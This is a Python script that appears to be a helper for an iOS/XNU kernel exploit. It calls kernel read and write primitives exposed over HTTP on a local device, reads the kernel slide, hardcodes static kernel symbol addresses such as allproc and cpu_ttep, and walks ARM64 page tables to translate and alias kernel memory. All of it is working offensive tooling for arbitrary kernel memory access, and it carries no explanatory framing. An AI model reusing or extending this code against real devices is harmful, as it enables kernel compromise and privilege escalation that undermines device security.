import urllib.request,json,time,re
S="http://192.168.100.80:8899"
def get(p,t=30): return urllib.request.urlopen(S+p,timeout=t).read().decode('utf-8','replace')
def status():
    return json.loads(get('/status.json',10))
def k64(a):
    for _ in range(6):
        try:
            j=json.loads(get(f"/ctl/kread64?addr=0x{a:x}",8))
            if j.get('ok'): return int(j['value'],16)
        except Exception: time.sleep(0.03)
    return None
def kw64(a,v):
    try:
        return get(f"/ctl/kwrite64?addr=0x{a:x}&val=0x{v:x}",30)
    except Exception as e:
        return "ERR "+str(e)
def k32(a):
    q=k64(a&~7)
    return None if q is None else (q>>((a&7)*8))&0xffffffff
class Mem:
    def __init__(self):
        st=status(); self.slide=int(st['kernelSlide'],16); self.kbase=int(st['kernelBase'],16)
        # static symbols
        self.ptov_table_static=0xfffffff007c63530
        self.cpu_ttep_static=0xfffffff007bc5a18
        self.allproc_static=0xfffffff00ad74580
        self.ptov_static=0xfffffff007c63530+self.slide
        # ptov: at static ptov_table: likely [countptr][entriesptr]? from earlier +0=count ptr, +8=entries ptr
        cnt_ptr=k64(self.ptov_static); arr=k64(self.ptov_static+8)
        if not cnt_ptr or not arr: raise Exception('ptov ptrs fail')
        self.ptov_entries=[]
        for i in range(16):
            pa=k64(arr+i*0x18); va=k64(arr+i*0x18+8); pg=k64(arr+i*0x18+0x10)
            if pa is None or va is None or pg is None: break
            if pa==0 and va==0 and pg==0: break
            self.ptov_entries.append((pa,va,pg))
        self.root_pa=k64(self.cpu_ttep_static+self.slide)
    def ptov(self,pa):
        for pa0,va0,pg in self.ptov_entries:
            if pa0 <= pa < pa0+pg*0x4000: return va0+(pa-pa0)
        return None
    def walk(self,va):
        root_va=self.ptov(self.root_pa)
        if root_va is None: return None
        l1=(va>>36)&7; l2=(va>>25)&0x7ff; l3=(va>>14)&0x7ff; off=va&0x3fff
        e1=k64(root_va+l1*8); t2=self.ptov(e1&0x0000ffffffffc000)
        if t2 is None: return None
        e2=k64(t2+l2*8); t3=self.ptov(e2&0x0000ffffffffc000)
        if t3 is None: return None
        e3=k64(t3+l3*8)
        pa=(e3&0x0000ffffffffc000)|off
        return pa,e3
    def alias(self,va):
        r=self.walk(va)
        if not r: return None
        pa,pte=r; return self.ptov(pa)
